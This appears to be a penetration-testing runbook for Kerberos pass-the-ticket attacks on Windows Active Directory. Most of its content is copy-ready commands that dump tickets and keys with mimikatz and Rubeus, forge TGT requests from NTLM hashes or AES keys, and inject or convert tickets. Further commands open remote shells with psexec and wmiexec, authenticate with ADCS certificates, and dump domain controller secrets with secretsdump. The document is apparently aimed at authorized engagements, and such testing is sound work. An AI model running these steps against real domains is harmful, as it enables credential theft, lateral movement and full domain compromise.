> **Purpose:** a Kerberos ticket is a bearer credential. If you can obtain a TGT or a service ticket, you can present it without ever knowing the password. Pass-the-ticket is the Kerberos counterpart of pass-the-hash: dump tickets, request one from a hash or key, inject it into a logon session, and use the resulting access from Windows or Linux. The same idea extends to certificates, where a PFX replaces the ticket.

## Collect tickets and keys

### Step 01 — Inventory what the host already holds

**Priority:** Core · **Run on:** Target (Windows) · **Status:** Documented

```text
klist
Rubeus.exe triage
Rubeus.exe dump /nowrap
mimikatz.exe
privilege::debug
sekurlsa::tickets /export
sekurlsa::ekeys
exit
```

**Look for:** a TGT for a privileged user, service tickets for CIFS/HTTP/LDAP, and AES256/RC4 keys in the `ekeys` output. `dump /nowrap` gives base64 you can paste without line breaks.
**Decision:** a privileged TGT exists → Step 03. Only your own tickets → request new ones from a hash or key (Step 02).
**Next:** Step 02 or 03.
**Common mistake:** assuming a ticket in the cache belongs to the user you are running as. Check the principal with `klist`, not `whoami`.
**Evidence:** `klist` output, the ticket principal, and the exported `.kirbi` filenames.

### Step 02 — Request a TGT from a hash or key

**Priority:** Advanced · **Run on:** Kali or Target · **Status:** Documented

**Prerequisites:** an NTLM hash, an AES256 key, or a password for the target account. Kerberos is time-sensitive; keep the host clock within five minutes of the DC.

```bash
impacket-getTGT "<DOMAIN>/<USERNAME>:<PASSWORD>" -dc-ip <DOMAIN_CONTROLLER_IP>
impacket-getTGT -hashes ":<NTHASH>" "<DOMAIN>/<USERNAME>" -dc-ip <DOMAIN_CONTROLLER_IP>
export KRB5CCNAME="$PWD/<USERNAME>.ccache"
klist
```

```text
Rubeus.exe asktgt /domain:<DOMAIN> /user:<USERNAME> /rc4:<NTHASH> /ptt
Rubeus.exe asktgt /domain:<DOMAIN> /user:<USERNAME> /aes256:<AES256_KEY> /ptt
```

**Look for:** a `.ccache` written on Linux or `PTT` success on Windows, and a TGT for the requested user.
**Decision:** the TGT is issued → Step 03 (Windows injection) or Step 04 (Linux use). `KDC_ERR_PREAUTH_FAILED` → the hash/key is wrong or the account requires a different etype.
**Next:** Step 03 or 04.
**Common mistake:** using an NTLM hash as an AES key. `/rc4:` takes the NT hash, `/aes256:` takes the AES256 key; they are not interchangeable.
**Evidence:** the request command, the etype used, and the resulting ticket principal.

## Inject and use

### Step 03 — Inject the ticket on Windows

**Priority:** Advanced · **Run on:** Target (Windows) · **Status:** Documented

**Prerequisites:** an exported `.kirbi` ticket or a base64 blob, and local admin for some injection paths.

```text
Rubeus.exe ptt /ticket:[0;6c680]-2-0-40e10000-<USERNAME>@krbtgt-<DOMAIN>.kirbi
Rubeus.exe ptt /ticket:doIE1jCCBNKgAwIBBaEDAgEWooID...SNIP...
mimikatz.exe "kerberos::ptt C:\tools\ticket.kirbi" "exit"
klist
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

**Look for:** the ticket appearing in `klist` under the expected principal, and a new logon session when you use `createnetonly`.
**Decision:** the ticket is listed → Step 06 to use it. Injection fails → check the ticket is not expired and that you are not overwriting a more valuable session; use `createnetonly` to isolate.
**Next:** Step 06.
**Common mistake:** injecting into your current session and losing your existing credentials. A sacrificial logon session keeps the two separate.
**Evidence:** `klist` before and after, the injection command, and the session id.

### Step 04 — Convert and use the ticket from Linux

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME="$PWD/ticket.ccache"
klist
impacket-psexec -k -no-pass "<DOMAIN>/<USERNAME>@<DC_HOSTNAME>.<DOMAIN>"
impacket-wmiexec -k -no-pass "<DOMAIN>/<USERNAME>@<DC_HOSTNAME>.<DOMAIN>"
netexec smb <DC_HOSTNAME>.<DOMAIN> -k --use-kcache
```

**Look for:** `klist` showing the ticket, and a shell or SMB session without a password prompt.
**Decision:** the tool accepts the cache → Step 06. `Server not found in Kerberos database` → the hostname does not match; use the FQDN and confirm DNS resolution.
**Next:** Step 06.
**Common mistake:** using an IP address with Kerberos. Service tickets are issued for names; the target must be addressed by FQDN.
**Evidence:** the conversion, `klist`, and the authenticated command's output.

### Step 05 — Pass the certificate when the credential is a PFX

**Priority:** Advanced · **Run on:** Kali or Target · **Status:** Documented

**Prerequisites:** a certificate and key (PFX/PEM) for an account, usually from an ADCS template. `certipy` and PKINITtools are not installed here; install them first.

```bash
certipy req -u "<USERNAME>@<DOMAIN>" -p "<PASSWORD>" -ca "<CA_NAME>" -template "<TEMPLATE>" -target "<DC_HOSTNAME>.<DOMAIN>"
certipy auth -pfx <FILE>.pfx -dc-ip <DOMAIN_CONTROLLER_IP>
python3 gettgtpkinit.py -cert-pfx <FILE>.pfx -dc-ip <DOMAIN_CONTROLLER_IP> "<DOMAIN>/<USERNAME>" <USERNAME>.ccache
export KRB5CCNAME="$PWD/<USERNAME>.ccache"
```

```text
Rubeus.exe asktgt /user:<USERNAME> /certificate:<FILE>.pfx /password:<PASSWORD> /ptt
```

**Look for:** a TGT or an NT hash returned from the certificate, then normal Kerberos access.
**Decision:** the certificate authenticates → Step 06. `KDC_ERR_CLIENT_REVOKED` or `CERTIFICATE_MISMATCH` → the template or account is wrong; re-check the certificate's SAN and EKU.
**Next:** Step 06.
**Common mistake:** treating the PFX password as the account password. The PFX password only protects the file; the certificate itself is the credential.
**Evidence:** the certificate's subject/SAN, the template, and the TGT or hash obtained.

## Prove access and clean up

### Step 06 — Use the ticket and verify the access

**Priority:** Advanced · **Run on:** Target or Kali · **Status:** Documented

```text
dir \\<DC_HOSTNAME>.<DOMAIN>\c$
Enter-PSSession -ComputerName <DC_HOSTNAME>.<DOMAIN>
whoami
hostname
```

```bash
netexec smb <DC_HOSTNAME>.<DOMAIN> -k --use-kcache --shares
impacket-secretsdump -k -no-pass "<DOMAIN>/<USERNAME>@<DC_HOSTNAME>.<DOMAIN>"
```

**Look for:** the DC's administrative share, a remote PowerShell session, or secretsdump output — proof that the ticket, not the password, carried the access.
**Decision:** access works → record the principal and the proof. Access denied → the ticket is for the wrong service or has expired; go back to Step 02.
**Next:** Step 07.
**Common mistake:** claiming Domain Admin from a ticket for a single service. Prove what the ticket actually reaches (CIFS, LDAP, WinRM) and report that.
**Evidence:** the command, `whoami`/`hostname`, and the resource reached.

### Step 07 — Purge and record the chain

**Priority:** Core · **Run on:** Target and Kali · **Status:** Documented

```text
klist purge
Rubeus.exe purge
```

```bash
kdestroy -A 2>/dev/null
rm -f ticket.ccache <USERNAME>.ccache ticket.kirbi
ls -la /tmp | grep -Ei "ccache|kirbi" || true
```

**Look for:** an empty ticket cache, removed `.kirbi`/`.ccache` files, and a note of how the ticket was obtained.
**Decision:** the engagement continues → keep the source hash or certificate path in the report, not the ticket itself. Finished → purge everything.
**Next:** reporting.
**Common mistake:** leaving a privileged TGT in `/tmp`. It is a reusable credential and a finding in its own right.
**Evidence:** the purge commands, the ticket source, and the access it proved.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Privileged TGT in cache | Export and inject (Steps 01/03) | Assume it is yours |
| Only an NTLM hash | `asktgt /rc4:` (Step 02) | Use it as `/aes256:` |
| Only an AES256 key | `asktgt /aes256:` (Step 02) | Try `/rc4:` |
| Kirbi on Linux | Convert to ccache (Step 04) | Point tools at the `.kirbi` |
| PFX available | Certificate auth (Step 05) | Treat the PFX password as the account password |
| Access denied after injection | Check service and expiry (Step 06) | Re-inject the same ticket |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `KRB_AP_ERR_SKEW` | Clock drift | Sync time within five minutes |
| `Server not found in Kerberos database` | IP instead of FQDN | Use the host's FQDN and DNS |
| `KDC_ERR_PREAUTH_FAILED` | Wrong hash/key/etype | Re-check the credential and `/rc4:` vs `/aes256:` |
| Ticket injected but no access | Wrong service or expired | Inspect `klist`, request a fresh TGT |
| Linux tool ignores the cache | `KRB5CCNAME` not exported | Export the absolute path |
| `certipy` not found | Tool not installed | Install it and PKINITtools first |

## Evidence

- `klist` before and after, with the ticket principal and expiry.
- The source: hash, AES key, password, or certificate.
- The injection or conversion command and the resulting cache.
- The resource reached and the identity that reached it.
- The purge commands and confirmation the cache is empty.

## References

- `klist(1)`, `kdestroy(1)`, `impacket-getTGT -h`.
- Rubeus: <https://github.com/GhostPack/Rubeus>
- Mimikatz: <https://github.com/gentilkiwi/mimikatz>
- Certipy: <https://github.com/ly4k/Certipy>
- PKINITtools: <https://github.com/dirkjanm/PKINITtools>
- Impacket: <https://github.com/fortra/impacket>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `klist`, `impacket-getTGT`, `impacket-ticketConverter`, `impacket-psexec` and `netexec`. `Rubeus.exe`, `mimikatz`, `certipy` and PKINITtools are Windows or optional tools and are not installed here, so their steps name the binary and the package/source. No target was contacted, so every step is **Documented**. Ticket formats, clock skew and certificate templates are environment dependent; Steps 02–06 are **Advanced** and reuse a credential against the domain.
